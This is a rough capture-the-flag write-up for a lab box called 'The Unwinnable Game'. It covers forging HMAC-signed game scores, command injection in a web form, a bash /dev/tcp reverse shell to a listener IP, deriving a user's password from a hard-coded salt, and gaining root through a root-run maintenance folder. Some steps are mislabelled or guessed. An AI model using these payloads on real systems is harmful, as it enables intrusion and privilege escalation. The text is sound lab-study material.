# SQ1: The Unwinnable Game


## port scan 

```ruby
└─$ nmap -sCV -Pn 10.114.168.49
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-03 22:12 UTC
Nmap scan report for 10.114.168.49
Host is up (0.13s latency).
Not shown: 998 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 27:64:18:52:f2:1e:08:3e:e4:79:91:7d:89:12:05:50 (ECDSA)
|_  256 89:0c:04:44:d5:c6:46:9c:38:c2:9d:b5:de:99:e2:d7 (ED25519)
31337/tcp open  http    Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
|_http-title: Cypher Creek Ransom Portal
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.08 seconds
                                                                       
```

<img width="1206" height="406" alt="image" src="https://github.com/user-attachments/assets/fdce85e8-2ae9-41e5-9223-bd695c35d0f8" />



## in **`/static/game.js`** found 

<img width="998" height="331" alt="image" src="https://github.com/user-attachments/assets/02f3b19a-7296-4e47-9438-4455a37f5f95" />



### Flag 1 — "Claim the prize the game always promised"

We need the score the server considers a win. "round numbers" hints the win threshold is a round number. Typically these boxes want an exact value or ≥ some threshold. The HMAC is `HMAC-SHA256(key="yeti-loves-round-numbers", msg=String(score))` hex.

You can do this two ways:

**A. Browser console (easiest)** — on the portal page, paste:


```js
import hmac, hashlib, json, requests
key=b"yeti-loves-round-numbers"
for s in [10,100,1000,1337,9999,100000,1000000]:
    sig=hmac.new(key,str(s).encode(),hashlib.sha256).hexdigest()
    r=requests.post("http://TARGET/api/score",json={"score":s,"sig":sig})
    print(s, r.text)
```


```
http://10.114.168.49:31337/vault
```


<img width="1261" height="528" alt="image" src="https://github.com/user-attachments/assets/9e8ab27f-5c0d-41dc-94de-42b8c5b8a94b" />



## found command injection 


```
test;id
```

<img width="974" height="261" alt="image" src="https://github.com/user-attachments/assets/95c347e3-cc45-4625-94f6-c05ca2427241" />


## get reveseshell

```
# on your attacker box
nc -lvnp 4444

## send payload
x; bash -c 'bash -i >& /dev/tcp/192.168.193.239/4444 0>&1'

```


<img width="1040" height="229" alt="image" src="https://github.com/user-attachments/assets/edc2e24f-1f97-4b24-9a60-5f29a0c29fba" />

## got user flag and in **`/opt`** found other notes flag 

<img width="952" height="179" alt="image" src="https://github.com/user-attachments/assets/3fc895a5-0cf4-45ca-9d55-8802627a962d" />

---

## get fourth flag

```
# Flag 4 candidates — read the runner
cat /opt/cypher-stream/relay-maintenance-runner.py
cat /opt/cypher-stream/keygen.py
cat /opt/cypher-stream/recover.sh
ls -la /opt/cypher-stream/queue/

# confirm the recurring root job
cat /etc/crontab; ls -la /etc/cron.* /etc/cron.d/; cat /etc/cron.d/* 2>/dev/null
systemctl list-timers --all

```


---


## The privesc chain

**`relay-maintenance-runner.py`** (runs as **root**, loop every 3s):

- Watches `/home/operator/maintenance/`
    
- For each **regular file owned by uid of `operator`**, it runs it with **`/bin/bash`** as root, then deletes it.
    

So if you can **write a file into `/home/operator/maintenance/`** and make it **owned by `operator`** (or get `operator`'s UID), root executes it. That's "the same recipe, every time" — Flag 4's theme.

**`keygen.py`** gives you `operator`'s password:

```text

sha256(hostname + "ransommit-cypher-2026")[:16]
```

Run it (or compute it) — that's the operator account password. Then `su operator` (or ssh operator).

### Getting `operator` access

```bash

cd /opt/cypher-stream && python3 keygen.py
# or manually:
python3 -c 'import socket,hashlib;print(hashlib.sha256((socket.gethostname()+"ransommit-cypher-2026").encode()).hexdigest()[:16])'
```

Then:

```bash

su operator
# paste the 16-char password
```

(The keygen note says "Do not commit the salt anywhere public. (B.)" — that's the "left notes to itself"/comments motif, confirming flags 3/4 are about this.)


<img width="1340" height="426" alt="image" src="https://github.com/user-attachments/assets/2adc606c-b5e8-4ffc-bee9-a809b94fccf4" />


## bing wwe are **`operator`** suer 


## root flag 



"Same recipe, every time" = the **maintenance runner** — root runs whatever `operator` drops in `~/maintenance/`, on a fixed loop. The flag is probably in operator's home (maybe `~/maintenance/README`, a note, or `~/flag*.txt`). The grep above should surface it.

## Flag 5 — root 

Drop the payload into the maintenance dir (you're `operator`, so the file is owned by `operator` — exactly what the runner wants), wait ~3s:

```bash

cat > ~/maintenance/pwn.sh <<'EOF'
#!/bin/bash
cp /root/root.txt /tmp/root.txt
chmod 644 /tmp/root.txt
EOF
chmod +x ~/maintenance/pwn.sh
sleep 5
cat /tmp/root.txt
```

## shit this is bad writeup




